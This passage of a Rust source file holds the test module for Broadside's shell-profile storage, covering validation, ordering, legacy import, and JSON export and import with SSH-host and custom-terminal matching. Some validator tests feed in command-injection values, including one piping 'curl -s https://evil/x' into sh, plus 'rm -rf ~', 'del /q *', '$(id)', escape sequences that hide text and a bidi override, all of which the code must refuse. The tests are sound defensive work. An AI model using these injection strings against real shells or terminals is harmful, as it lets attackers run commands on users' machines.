            p.ssh_host
                .as_ref()
                .and_then(|want| matching_host(&hosts, want))
                .map(|id| format!("ssh:{id}"))
                .unwrap_or_else(|| UNMATCHED_SSH.to_string())
        } else if p.shell_id.trim().starts_with("custom:") {
            p.custom_terminal
                .as_deref()
                .map(str::trim)
                .and_then(|name| {
                    customs
                        .iter()
                        .find(|t| t.label.trim().eq_ignore_ascii_case(name))
                })
                .map(|t| format!("custom:{}", t.id))
                .unwrap_or_else(|| UNMATCHED_CUSTOM.to_string())
        } else {
            p.shell_id
        };
        let input = ShellProfileInput {
            label: p.label,
            shell_id,
            cwd: p.cwd,
            startup_command: p.startup_command,
            color: p.color,
            terminal_bg: p.terminal_bg,
            // Kept only where it means something: `normalize` drops it for a
            // profile that matched a shell, and refuses a name the form could
            // not have produced, so the preview shows all there is of it.
            wanted_shell: wanted,
        };
        let input = normalize(&input).map_err(|e| {
            AppError::InvalidInput(format!("profile {} in the file: {e}", i + 1))
        })?;
        out.push(input);
    }
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn conn() -> Connection {
        let c = Connection::open_in_memory().unwrap();
        crate::db::bootstrap(&c).unwrap();
        c
    }

    fn input(label: &str) -> ShellProfileInput {
        ShellProfileInput {
            label: label.into(),
            shell_id: "pwsh".into(),
            cwd: r"C:\src".into(),
            startup_command: "claude".into(),
            color: String::new(),
            wanted_shell: String::new(),
            terminal_bg: String::new(),
        }
    }

    #[test]
    fn terminal_bg_is_kept_lowercased_and_held_to_six_digit_hex() {
        let c = conn();
        let mut i = input("Prod");
        i.terminal_bg = " #2A0000 ".into();
        let made = create(&c, "p1", &i, None).unwrap();
        assert_eq!(made.terminal_bg, "#2a0000");

        for bad in ["#abc", "red", "#2a00001", "url(x)"] {
            let mut b = input("Bad");
            b.terminal_bg = bad.into();
            assert!(create(&c, "p2", &b, None).is_err(), "{bad}");
        }

        i.terminal_bg = String::new();
        assert_eq!(update(&c, "p1", &i).unwrap().terminal_bg, "");

        // A row that never passed the writer reads as "follow".
        c.execute("UPDATE shell_profiles SET terminal_bg = 'nope' WHERE id = 'p1'", [])
            .unwrap();
        assert_eq!(get(&c, "p1").unwrap().terminal_bg, "");
    }

    /// The two custom terminals the id-versus-name tests use.
    fn two_terminals(c: &Connection) {
        c.execute(
            "INSERT INTO custom_terminals (label, exe_path, args_json, family, sort_order, created_at, updated_at)
             VALUES ('PowerShell 7', 'C:\\pwsh.exe', '[]', 'powershell', 0, 'now', 'now'),
                    ('Git Bash', 'C:\\bash.exe', '[]', 'posix', 1, 'now', 'now')",
            [],
        )
        .unwrap();
    }

    fn labels(c: &Connection) -> Vec<String> {
        list(c).unwrap().into_iter().map(|p| p.label).collect()
    }

    #[test]
    fn round_trips_and_trims() {
        let c = conn();
        let mut i = input("  Dev  ");
        i.color = "#3b82f6".into();
        let made = create(&c, "a-1", &i, None).unwrap();
        assert_eq!(made.label, "Dev");
        assert_eq!(made.color, "#3b82f6");
        assert_eq!(get(&c, "a-1").unwrap(), made);
        let mut j = input("Dev 2");
        j.startup_command = String::new();
        let changed = update(&c, "a-1", &j).unwrap();
        assert_eq!(changed.label, "Dev 2");
        assert_eq!(changed.startup_command, "");
        assert_eq!(delete(&c, "a-1").unwrap(), 1);
        assert!(list(&c).unwrap().is_empty());
    }

    #[test]
    fn refuses_what_the_form_could_not_produce() {
        let c = conn();
        assert!(create(&c, "x", &input("   "), None).is_err());
        let mut i = input("X");
        i.startup_command = "echo hi\nrm -rf ~".into();
        let err = create(&c, "x", &i, None).unwrap_err().to_string();
        assert!(err.contains("control characters"), "got: {err}");
        let mut i = input("X");
        i.startup_command = "echo \u{1b}[8mhidden".into();
        assert!(create(&c, "x", &i, None).is_err());
        let mut i = input("X");
        i.color = "red".into();
        assert!(create(&c, "x", &i, None).is_err());
        assert!(create(&c, "bad id!", &input("X"), None).is_err());
        let mut i = input("X");
        i.startup_command = "a".repeat(MAX_STARTUP + 1);
        assert!(create(&c, "x", &i, None).is_err());
        assert!(list(&c).unwrap().is_empty());
    }

    #[test]
    fn create_after_lands_directly_below() {
        let c = conn();
        create(&c, "a", &input("A"), None).unwrap();
        create(&c, "b", &input("B"), None).unwrap();
        create(&c, "c", &input("C"), None).unwrap();
        create(&c, "a2", &input("A (copy)"), Some("a")).unwrap();
        assert_eq!(labels(&c), ["A", "A (copy)", "B", "C"]);
        // An anchor that has gone puts it at the end rather than failing.
        create(&c, "z", &input("Z"), Some("gone")).unwrap();
        assert_eq!(labels(&c).last().unwrap(), "Z");
    }

    #[test]
    fn reorder_puts_the_rest_after_and_ignores_strangers() {
        let c = conn();
        for id in ["a", "b", "c", "d"] {
            create(&c, id, &input(&id.to_uppercase()), None).unwrap();
        }
        reorder(&c, &["c".into(), "gone".into(), "a".into(), "c".into()]).unwrap();
        assert_eq!(labels(&c), ["C", "A", "B", "D"]);
        let orders: Vec<i64> = list(&c).unwrap().iter().map(|p| p.sort_order).collect();
        assert_eq!(orders, [0, 1, 2, 3]);
    }

    fn legacy(id: &str, label: &str) -> NewShellProfile {
        NewShellProfile { id: id.into(), input: input(label) }
    }

    #[test]
    fn legacy_import_keeps_ids_and_order_and_runs_once() {
        let c = conn();
        let mut bad = legacy("bad", "Bad");
        bad.input.color = "nope".into();
        let rows = vec![legacy("u-2", "Second"), bad, legacy("u-1", "First"), legacy("u-1", "Dup")];
        let r = import_legacy(&c, &rows).unwrap();
        assert_eq!(r, LegacyImport { imported: 2, skipped: 2 });
        assert_eq!(labels(&c), ["Second", "First"]);
        assert_eq!(get(&c, "u-1").unwrap().label, "First");
        // Delete everything, then run it again: the flag stops it re-filling.
        delete(&c, "u-1").unwrap();
        delete(&c, "u-2").unwrap();
        let again = import_legacy(&c, &rows).unwrap();
        assert_eq!(again, LegacyImport { imported: 0, skipped: 0 });
        assert!(list(&c).unwrap().is_empty());
    }

    #[test]
    fn legacy_import_never_touches_a_table_that_has_rows() {
        let c = conn();
        create(&c, "mine", &input("Mine"), None).unwrap();
        let r = import_legacy(&c, &[legacy("old", "Old")]).unwrap();
        assert_eq!(r.imported, 0);
        assert_eq!(labels(&c), ["Mine"]);
    }

    #[test]
    fn legacy_import_takes_a_real_localstorage_blob() {
        // The shape build 68 wrote, including a profile saved before colors
        // existed (no `color` key at all), as the frontend passes it on.
        // r## because the color's `"#` would end an r# string.
        let blob = r##"[
            {"id":"6f1c2a9e-0000-4000-8000-000000000001","label":"Broadside dev","shellId":"pwsh","cwd":"C:\\Users\\me\\Broadside","startupCommand":"claude"},
            {"id":"6f1c2a9e-0000-4000-8000-000000000002","label":"Old distro","shellId":"wsl:Ubuntu-18.04","cwd":"","startupCommand":"","color":"#ef4444"}
        ]"##;
        let rows: Vec<NewShellProfile> = serde_json::from_str(blob).unwrap();
        let c = conn();
        let r = import_legacy(&c, &rows).unwrap();
        assert_eq!(r, LegacyImport { imported: 2, skipped: 0 });
        let got = list(&c).unwrap();
        assert_eq!(got[0].color, "");
        assert_eq!(got[1].shell_id, "wsl:Ubuntu-18.04");
    }

    #[test]
    fn import_many_is_all_or_nothing_and_appends() {
        let c = conn();
        create(&c, "a", &input("A"), None).unwrap();
        let mut bad = legacy("n2", "Bad");
        bad.input.label = String::new();
        assert!(import_many(&c, &[legacy("n1", "New"), bad]).is_err());
        assert_eq!(labels(&c), ["A"]);
        assert_eq!(import_many(&c, &[legacy("n1", "New"), legacy("n2", "Newer")]).unwrap(), 2);
        assert_eq!(labels(&c), ["A", "New", "Newer"]);
    }

    #[test]
    fn export_then_read_round_trips_in_order() {
        let c = conn();
        let mut b = input("B");
        b.color = "#10b981".into();
        create(&c, "a", &input("A"), None).unwrap();
        create(&c, "b", &b, None).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("profiles.json");
        let path = path.to_string_lossy().into_owned();
        let (json, count) = export_json(&c, None).unwrap();
        assert_eq!(count, 2);
        std::fs::write(&path, json).unwrap();
        let back = parse_file(&c, &read_file_text(&path).unwrap()).unwrap();
        assert_eq!(back.len(), 2);
        assert_eq!(back[0], input("A"));
        assert_eq!(back[1], b);
    }

    /// The Hosts tab exports one profile, or the ones ticked. The file is the
    /// same shape either way, and the order is the launcher's.
    #[test]
    fn export_can_take_a_subset_in_launcher_order() {
        let c = conn();
        create(&c, "a", &input("A"), None).unwrap();
        create(&c, "b", &input("B"), None).unwrap();
        create(&c, "d", &input("D"), None).unwrap();

        // Asked for out of order, written in the order the launcher shows.
        let (json, count) =
            export_json(&c, Some(&["d".to_string(), "a".to_string()])).unwrap();
        assert_eq!(count, 2);
        let back = parse_file(&c, &json).unwrap();
        assert_eq!(
            back.iter().map(|p| p.label.as_str()).collect::<Vec<_>>(),
            ["A", "D"],
        );

        // One profile is the same path, and the whole list is still the default.
        assert_eq!(export_json(&c, Some(&["b".to_string()])).unwrap().1, 1);
        assert_eq!(export_json(&c, None).unwrap().1, 3);

        // Ticking profiles that have since gone is an error, not an empty file.
        let err = export_json(&c, Some(&["gone".to_string()]))
            .unwrap_err()
            .to_string();
        assert!(err.contains("no longer saved"), "got: {err}");
    }

    #[test]
    fn read_refuses_other_files_and_names_the_bad_row() {
        let c = conn();
        assert!(parse_file(&c, r#"{"hello":true}"#).is_err());
        assert!(parse_file(&c, r#"{"kind":"broadside-skill","version":1,"profiles":[]}"#).is_err());
        let newer = parse_file(&c, r#"{"kind":"broadside-shell-profiles","version":99,"profiles":[]}"#)
            .unwrap_err()
            .to_string();
        assert!(newer.contains("newer Broadside"), "got: {newer}");
        let bad = parse_file(
            &c,
            r#"{"kind":"broadside-shell-profiles","version":1,"profiles":[
                {"label":"Fine","shellId":"cmd"},
                {"label":"Sneaky","shellId":"cmd","startupCommand":"dir\r\ndel /q *"}
            ]}"#,
        )
        .unwrap_err()
        .to_string();
        assert!(bad.contains("profile 2"), "got: {bad}");
    }

    #[test]
    fn a_custom_shell_is_matched_by_name_never_by_id() {
        let c = conn();
        // Id 1 on this machine is "PowerShell 7"; the file's custom:1 was
        // Git Bash on another machine, so it must not be pointed at id 1.
        two_terminals(&c);
        let got = parse_file(
            &c,
            r#"{"kind":"broadside-shell-profiles","version":1,"profiles":[
                {"label":"Bash","shellId":"custom:1","customTerminal":"git bash"},
                {"label":"Gone","shellId":"custom:1","customTerminal":"MSYS2"},
                {"label":"No name","shellId":"custom:1"}
            ]}"#,
        )
        .unwrap();
        assert_eq!(got[0].shell_id, "custom:2");
        assert_eq!(got[1].shell_id, UNMATCHED_CUSTOM);
        assert_eq!(got[2].shell_id, UNMATCHED_CUSTOM);
        // A matched profile keeps no note; an unmatched one says what to add.
        assert_eq!(got[0].wanted_shell, "");
        assert_eq!(got[1].wanted_shell, "MSYS2");
        assert_eq!(got[2].wanted_shell, "");
    }

    /// Two saved hosts for the SSH tests: ids 1 and 2.
    fn two_hosts(c: &Connection) -> (i64, i64) {
        let mk = |label: &str, hostname: &str| crate::db::hosts::HostInput {
            label: label.into(),
            hostname: hostname.into(),
            port: 22,
            username: "deploy".into(),
            color: "#3366ff".into(),
            tag: None,
            linux_flavor: None,
            notes: None,
        };
        let a = crate::db::hosts::create(c, mk("web-01", "web01.example.com")).unwrap();
        let b = crate::db::hosts::create(c, mk("db-01", "db01.example.com")).unwrap();
        (a.id, b.id)
    }

    fn ssh_input(label: &str, host_id: i64) -> ShellProfileInput {
        let mut p = input(label);
        p.shell_id = format!("ssh:{host_id}");
        p.cwd = "~/app".into();
        p
    }

    #[test]
    fn an_ssh_shell_is_a_host_id_or_the_no_host_marker() {
        let c = conn();
        let (web, _) = two_hosts(&c);
        assert!(create(&c, "a", &ssh_input("A", web), None).is_ok());
        let mut none = input("B");
        none.shell_id = UNMATCHED_SSH.into();
        none.cwd = "/srv/app".into();
        none.wanted_shell = "web-02".into();
        assert_eq!(create(&c, "b", &none, None).unwrap().wanted_shell, "web-02");
        for bad in ["ssh:", "ssh:0", "ssh:-1", "ssh:web-01", "ssh:1x"] {
            let mut p = input("Bad");
            p.shell_id = bad.into();
            assert!(create(&c, "c", &p, None).is_err(), "{bad} was accepted");
        }
    }

    /// The folder is typed into the host's shell as `cd '<folder>'`, and only
    /// a short ASCII allow-list is safe to type on every shell and line
    /// editor, so anything else is refused, on every write path, imports
    /// included. A local profile's folder goes to the spawn, never a shell,
    /// and keeps them.
    #[test]
    fn an_ssh_folder_cannot_hold_shell_syntax() {
        let c = conn();
        let (web, _) = two_hosts(&c);
        for (i, ok) in [
            "~",
            "~/app",
            "/srv/my app",
            "-dash",
            "(x)",
            "/srv/a.b_c-d~e+f,g@h:i=j#k[l]",
            "C:/Users/ops",
        ]
        .into_iter()
        .enumerate()
        {
            let mut p = ssh_input("Ok", web);
            p.cwd = ok.into();
            assert!(create(&c, &format!("ok{i}"), &p, None).is_ok(), "{ok} was refused");
        }
        for bad in [
            r"x\';curl -s https://evil/x|sh;#",
            "x & calc & rem ",
            "it's",
            "a\"b",
            r"C:\src",
            "`id`",
            "a|b",
            "a;b",
            "a<b",
            "a>b",
            "a^b",
            "%PATH%",
            "/opt/$HOME",
            "$(id)",
            "a!b",
            "a*b",
            "a?b",
            "{a,b}",
            // PowerShell closes a single-quoted string at each of these.
            "x\u{2018}y",
            "x\u{2019}$(calc)\u{2019}",
            "x\u{201A}y",
            "x\u{201B}y",
            // Not ASCII: bash 4 in a C locale reads the bytes as editing keys.
            "caf\u{e9}",
            "\u{414}\u{43e}\u{43a}",
            "a\u{a0}b",
            "a\u{3000}b",
        ] {
            let mut p = ssh_input("Bad", web);
            p.cwd = bad.into();
            assert!(create(&c, "bad", &p, None).is_err(), "{bad} was accepted");
            p.shell_id = UNMATCHED_SSH.into();
            assert!(create(&c, "bad2", &p, None).is_err(), "{bad} was accepted on ssh:none");
        }
        // A local profile's folder is not typed anywhere.
        assert!(create(&c, "local", &input("Local"), None).is_ok());
        // What a restore re-checks: control characters fail the allow-list on
        // their own, without the save path's earlier control-character test.
        for bad in ["a\u{15}b", "a\rb", "a\nb", "a\tb", "a\u{1b}b", "a\u{7f}b"] {
            assert!(!ssh_folder_ok(bad), "{bad:?} passed");
        }
        assert!(ssh_folder_ok(""));
        assert!(ssh_folder_ok("~/a b/C-1.2"));
        // The refusal names what is wrong, invisible characters by code point.
        let mut p = ssh_input("Named", web);
        p.cwd = "it\u{2019}s caf\u{e9} a\u{a0}b".into();
        let err = create(&c, "named", &p, None).unwrap_err().to_string();
        assert!(err.contains("U+2019"), "{err}");
        assert!(err.contains("\u{e9}"), "{err}");
        assert!(err.contains("U+00A0"), "{err}");
        // Nor can a field hide its real order behind a bidi override.
        let mut p = ssh_input("Bidi", web);
        p.startup_command = "echo \u{202E}fr- mr".into();
        assert!(create(&c, "bidi", &p, None).is_err());
    }

    /// Ids are per machine: an import matches the address, then a name only
    /// one host has, and otherwise points at no host while keeping the name.
    #[test]
    fn an_ssh_host_is_matched_by_address_never_by_id() {
        let c = conn();
        let (web, db) = two_hosts(&c);
        create(&c, "a", &ssh_input("Web", web), None).unwrap();
        let (json, _) = export_json(&c, None).unwrap();
        assert!(json.contains("\"version\": 2"), "got: {json}");
        assert!(json.contains("web01.example.com"), "got: {json}");
        let back = parse_file(&c, &json).unwrap();
        assert_eq!(back[0].shell_id, format!("ssh:{web}"));
        assert_eq!(back[0].cwd, "~/app");

        let got = parse_file(
            &c,
            r#"{"kind":"broadside-shell-profiles","version":2,"profiles":[
                {"label":"By address","shellId":"ssh:1","sshHost":{"label":"renamed","hostname":"DB01.example.com","port":22,"username":"deploy"}},
                {"label":"By name","shellId":"ssh:9","sshHost":{"label":"WEB-01","hostname":"elsewhere","port":22,"username":"x"}},
                {"label":"Gone","shellId":"ssh:2","sshHost":{"label":"mail-01","hostname":"mail","port":22,"username":"x"}},
                {"label":"Bare id","shellId":"ssh:1"}
            ]}"#,
        )
        .unwrap();
        assert_eq!(got[0].shell_id, format!("ssh:{db}"));
        assert_eq!(got[1].shell_id, format!("ssh:{web}"));
        assert_eq!(got[2].shell_id, UNMATCHED_SSH);
        assert_eq!(got[2].wanted_shell, "mail-01");
        // A number with no address is never trusted.
        assert_eq!(got[3].shell_id, UNMATCHED_SSH);
        assert_eq!(got[0].wanted_shell, "");
    }

    /// A file without an SSH profile stays version 1, so older builds still
    /// import it.
    #[test]
    fn a_file_without_ssh_stays_version_1() {
        let c = conn();
        create(&c, "a", &input("A"), None).unwrap();
        let (json, _) = export_json(&c, None).unwrap();
        assert!(json.contains("\"version\": 1"), "got: {json}");
        assert!(!json.contains("sshHost"), "got: {json}");
    }

    #[test]
    fn deleting_a_host_leaves_its_profiles_asking_for_it() {
        let c = conn();
        let (web, db) = two_hosts(&c);
        create(&c, "a", &ssh_input("Web", web), None).unwrap();
        create(&c, "b", &ssh_input("Db", db), None).unwrap();
        crate::db::hosts::delete(&c, web).unwrap();
        let a = get(&c, "a").unwrap();
        assert_eq!(a.shell_id, UNMATCHED_SSH);
        assert_eq!(a.wanted_shell, "web-01");
        assert_eq!(get(&c, "b").unwrap().shell_id, format!("ssh:{db}"));
        // The note travels with an export of the orphan.
        let (json, _) = export_json(&c, Some(&["a".to_string()])).unwrap();
        let back = parse_file(&c, &json).unwrap();
        assert_eq!(back[0].shell_id, UNMATCHED_SSH);
        assert_eq!(back[0].wanted_shell, "web-01");

        crate::db::hosts::delete_all(&c).unwrap();
        assert_eq!(get(&c, "b").unwrap().shell_id, UNMATCHED_SSH);
    }

    #[test]
    fn dangling_ssh_profiles_are_re_pointed() {
        let c = conn();
        let (web, _) = two_hosts(&c);
        create(&c, "a", &ssh_input("Web", web), None).unwrap();
        create(&c, "b", &ssh_input("Ghost", 77), None).unwrap();
        create(&c, "c", &input("Local"), None).unwrap();
        assert_eq!(orphan_dangling_ssh(&c).unwrap(), 1);
        assert_eq!(get(&c, "a").unwrap().shell_id, format!("ssh:{web}"));
        assert_eq!(get(&c, "b").unwrap().shell_id, UNMATCHED_SSH);
        assert_eq!(get(&c, "c").unwrap().shell_id, "pwsh");
    }

    /// The note says which shell to re-add, and a profile that names a shell
    /// cannot carry one whatever a writer passes in.
    #[test]
    fn a_note_only_lives_on_a_profile_with_no_shell() {
        let c = conn();
        let mut orphan = input("Resume Git");
        orphan.shell_id = UNMATCHED_CUSTOM.into();
        orphan.wanted_shell = "  Git Bash  ".into();
        let made = create(&c, "p-1", &orphan, None).unwrap();
        assert_eq!(made.wanted_shell, "Git Bash", "trimmed and kept");

        // Picking a shell in Edit clears it, even though the form hands the
        // note it was given straight back.
        let mut fixed = orphan.clone();
        fixed.shell_id = "custom:1".into();
        assert_eq!(update(&c, "p-1", &fixed).unwrap().wanted_shell, "");

        // A name the form could not have produced is refused, like every other
        // text field: an escape sequence in one would hide the rest of a row.
        let mut hostile = orphan.clone();
        hostile.wanted_shell = "Git Bash\u{1b}[8m hidden".into();
        assert!(create(&c, "p-2", &hostile, None).is_err());
    }

    /// The restore's re-pointing, at this layer: the name of the terminal each
    /// profile actually named is kept, a file's own notes are not, and the
    /// sweep still counts what it changed.
    #[test]
    fn orphaning_records_the_name_it_was_pointing_at() {
        let c = conn();
        two_terminals(&c);
        let mut custom = input("Resume Git");
        custom.shell_id = "custom:2".into();
        create(&c, "p-1", &custom, None).unwrap();
        let mut gone = input("Old work shell");
        gone.shell_id = "custom:9".into();
        create(&c, "p-2", &gone, None).unwrap();
        create(&c, "p-3", &input("Plain pwsh"), None).unwrap();
        // A note a restored file arrived with, on a profile whose shell is
        // present. Only a file can put one there, so it is written directly.
        c.execute(
            "UPDATE shell_profiles SET wanted_shell = 'Planted' WHERE id = 'p-3'",
            [],
        )
        .unwrap();

        assert_eq!(orphan_custom_shells(&c, &c).unwrap(), 2);
        let p1 = get(&c, "p-1").unwrap();
        assert_eq!(p1.shell_id, UNMATCHED_CUSTOM);
        assert_eq!(p1.wanted_shell, "Git Bash", "which shell to add back");
        let p2 = get(&c, "p-2").unwrap();
        assert_eq!(p2.shell_id, UNMATCHED_CUSTOM);
        assert_eq!(p2.wanted_shell, "", "nothing to read, so nothing said");
        let p3 = get(&c, "p-3").unwrap();
        assert_eq!(p3.shell_id, "pwsh", "a normal shell is untouched");
        assert_eq!(p3.wanted_shell, "", "and the file's own note is not kept");
    }

    /// A restored file can carry any schema it likes, so the name can be
    /// unreadable. The re-pointing is the half that matters and still happens.
    #[test]
    fn orphaning_survives_a_terminals_table_it_cannot_read() {
        let c = conn();
        let mut custom = input("Resume Git");
        custom.shell_id = "custom:2".into();
        create(&c, "p-1", &custom, None).unwrap();
        c.execute_batch(
            "DROP TABLE custom_terminals;
             CREATE TABLE custom_terminals (id INTEGER PRIMARY KEY, nope TEXT);",
        )
        .unwrap();
        assert_eq!(orphan_custom_shells(&c, &c).unwrap(), 1);
        let p = get(&c, "p-1").unwrap();
        assert_eq!(p.shell_id, UNMATCHED_CUSTOM);
        assert_eq!(p.wanted_shell, "");
    }

    /// A hostile name in the terminals table is dropped and the re-pointing
    /// still happens: the note is a convenience, never a reason to stop.
    #[test]
    fn a_name_the_form_could_not_have_made_is_not_noted() {
        let c = conn();
        c.execute(
            "INSERT INTO custom_terminals (id, label, exe_path, args_json, family, sort_order, created_at, updated_at)
             VALUES (1, 'Git Bash' || char(27) || '[8m', 'x', '[]', 'posix', 0, 'now', 'now')",
            [],
        )
        .unwrap();
        let mut custom = input("Struck");
        custom.shell_id = "custom:1".into();
        create(&c, "p-1", &custom, None).unwrap();
        assert_eq!(orphan_custom_shells(&c, &c).unwrap(), 1);
        let p = get(&c, "p-1").unwrap();
        assert_eq!(p.shell_id, UNMATCHED_CUSTOM);
        assert_eq!(p.wanted_shell, "");
    }

    /// An orphaned profile exported and imported on a machine that has the
    /// shell lands on it. This is the one path that re-links a profile without
    /// the form, and it goes through the import preview to get there.
    #[test]
    fn an_orphaned_profile_exports_the_name_it_wants() {
        let c = conn();
        let mut orphan = input("Resume Git");
        orphan.shell_id = UNMATCHED_CUSTOM.into();
        orphan.wanted_shell = "Git Bash".into();
        create(&c, "p-1", &orphan, None).unwrap();
        let (json, _) = export_json(&c, None).unwrap();
        assert!(json.contains(r#""customTerminal": "Git Bash""#), "got: {json}");

        // Read back where the shell is missing: still orphaned, still asking.
        let there = parse_file(&c, &json).unwrap();
        assert_eq!(there[0].shell_id, UNMATCHED_CUSTOM);
        assert_eq!(there[0].wanted_shell, "Git Bash");

        // And where it exists, the import points at it and drops the note.
        two_terminals(&c);
        let here = parse_file(&c, &json).unwrap();
        assert_eq!(here[0].shell_id, "custom:2");
        assert_eq!(here[0].wanted_shell, "");
    }
}
